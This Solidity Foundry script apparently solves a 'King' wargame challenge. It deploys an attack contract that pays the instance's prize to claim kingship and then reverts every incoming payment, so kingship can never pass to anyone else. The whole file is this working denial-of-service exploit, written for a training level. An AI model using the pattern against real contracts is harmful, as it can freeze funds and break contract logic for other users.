// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IKing {
    function prize() external view returns (uint256);
    function _king() external view returns (address);
}

contract KingSolve is Script {
    function run(address instance) external {
        uint256 prize = IKing(instance).prize();

        uint256 pk = vm.envUint("PRIVATE_KEY");

        vm.startBroadcast(pk);
        KingAttack atk = new KingAttack{value: prize}();
        atk.attack(instance);
        vm.stopBroadcast();
    }
}

contract KingAttack {
    constructor() payable {}

    function attack(address instance) public {
        (bool ok, ) = payable(instance).call{value: address(this).balance}("");
        require(ok);
    }

    receive() external payable {
        revert();
    }
}
